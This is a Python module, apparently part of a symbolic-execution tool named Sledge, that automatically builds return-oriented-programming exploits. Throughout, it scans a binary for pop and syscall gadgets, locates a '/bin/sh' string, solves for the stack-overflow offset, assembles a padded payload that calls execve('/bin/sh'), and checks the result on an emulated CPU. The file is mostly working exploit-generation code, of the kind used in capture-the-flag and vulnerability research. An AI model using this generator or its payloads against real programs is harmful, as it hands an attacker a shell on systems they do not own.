"""Automatic ROP chain synthesis: execve("/bin/sh") without a win function.

Sledge supplies the two things that are normally done by hand:

1. **Gadget discovery** — scan every byte offset of executable segments with the
   same decoder the engine uses (gadgets legitimately start mid-instruction),
   collecting `pop r64; ret` and `syscall; ret` sequences.
2. **Offset discovery** — symbolically solve the stack overflow for the exact
   input bytes that overwrite the saved return address (the engine's
   `controlled_offsets`), then place the synthesized chain there.

Every result is replayed on the concrete interpreter (and can be replayed on the
real CPU) before it is accepted.
"""

from __future__ import annotations

import struct

from . import x86
from .cpu import CPU, Memory
from .sym import SymbolicExecutor

REQUIRED = ("pop_rdi", "pop_rsi", "pop_rdx", "pop_rax", "syscall")


def _memory(image) -> Memory:
    mem = Memory()
    for seg in image.segments:
        if seg.filesize:
            mem.write(seg.vmaddr, image.data[seg.fileoff:seg.fileoff + seg.filesize])
    return mem


def find_gadgets(image) -> dict[str, list[int]]:
    mem = _memory(image)
    gadgets: dict[str, list[int]] = {name: [] for name in REQUIRED + ("ret",)}
    for seg in image.segments:
        if not seg.filesize:
            continue
        start, stop = seg.vmaddr, seg.vmaddr + seg.filesize
        for addr in range(start, stop):
            if not image.is_executable(addr):
                continue
            if mem.rb(addr) == 0xC3:
                gadgets["ret"].append(addr)
            try:
                insn = x86.decode(mem, addr)
            except x86.DecodeError:
                continue
            nxt = addr + insn.length
            if insn.op == "pop" and isinstance(insn.dst, x86.Reg) and insn.dst.size == 8:
                if mem.rb(nxt) == 0xC3:
                    gadgets.setdefault(f"pop_{x86.REG64[insn.dst.idx]}", []).append(addr)
            elif insn.op == "syscall" and mem.rb(nxt) == 0xC3:
                gadgets["syscall"].append(addr)
    return gadgets


def find_string(image, needle: bytes) -> int | None:
    """Map a string in the file image to its virtual address."""
    data = image.data
    off = data.find(needle)
    while off >= 0:
        for seg in image.segments:
            if seg.fileoff <= off < seg.fileoff + seg.filesize:
                return seg.vmaddr + (off - seg.fileoff)
        off = data.find(needle, off + 1)
    return None


def find_argv(image, binsh: int) -> int | None:
    """A static argv array {"/bin/sh", NULL} lets execve pass a valid argv."""
    mem = _memory(image)
    for seg in image.segments:
        if not seg.filesize:
            continue
        start = (seg.vmaddr + 7) & ~7
        stop = seg.vmaddr + seg.filesize
        for addr in range(start, stop - 15, 8):
            try:
                if mem.read_int(addr, 8) == binsh and mem.read_int(addr + 8, 8) == 0:
                    return addr
            except (IndexError, ValueError):
                continue
    return None


def synthesize_execve(image, input_size: int = 512) -> dict:
    gadgets = find_gadgets(image)
    missing = [g for g in REQUIRED if not gadgets.get(g)]
    if missing:
        return {"found": False, "reason": "missing gadgets: " + ", ".join(missing),
                "gadgets": gadgets}
    binsh = find_string(image, b"/bin/sh\x00")
    if binsh is None:
        return {"found": False, "reason": "no /bin/sh string", "gadgets": gadgets}

    first = gadgets["pop_rdi"][0]
    ex = SymbolicExecutor(image, input_size=input_size)
    probe = ex.explore("hijack", first)
    if not probe.get("found"):
        return {"found": False, "reason": "no rip control", "probe": probe,
                "gadgets": gadgets}
    if not probe.get("controlled_offsets"):
        return {"found": False, "reason": "no controlled bytes reported",
                "probe": probe, "gadgets": gadgets}

    offset = min(probe["controlled_offsets"])
    argv = find_argv(image, binsh)
    chain = [gadgets["pop_rdi"][0], binsh,
             gadgets["pop_rsi"][0], argv if argv is not None else 0,
             gadgets["pop_rdx"][0], 0,
             gadgets["pop_rax"][0], 59,
             gadgets["syscall"][0]]
    payload = b"A" * offset + b"".join(struct.pack("<Q", word) for word in chain)
    if len(payload) > input_size:
        return {"found": False, "reason": f"chain needs {len(payload)} bytes > input size",
                "offset": offset, "chain": chain}
    payload = payload.ljust(input_size, b"\x00")

    cpu = CPU(image, payload, record=True)
    concrete = cpu.run()
    verified = (concrete.status == "execve"
                and cpu.regs[0] == 59
                and cpu.execve_args is not None
                and cpu.mem.read(cpu.execve_args[0], 7) == b"/bin/sh")
    return {
        "found": True,
        "verified": verified,
        "offset": offset,
        "chain": chain,
        "payload": payload,
        "gadgets": gadgets,
        "argv": argv,
        "probe": {"states": probe["stats"]["states"],
                  "feasibility_queries": probe["stats"]["feasibility_queries"],
                  "elapsed": probe["stats"]["elapsed"]},
        "concrete": {"status": concrete.status, "pc": concrete.pc,
                     "steps": concrete.steps, "exit_code": concrete.exit_code},
    }


def describe(image, chain: list[int]) -> list[str]:
    rev = {}
    for name, value in image.symbols.items():
        rev.setdefault(value, name)
    out = []
    for word in chain:
        out.append(f"{word:#x}  {rev.get(word, '')}")
    return out
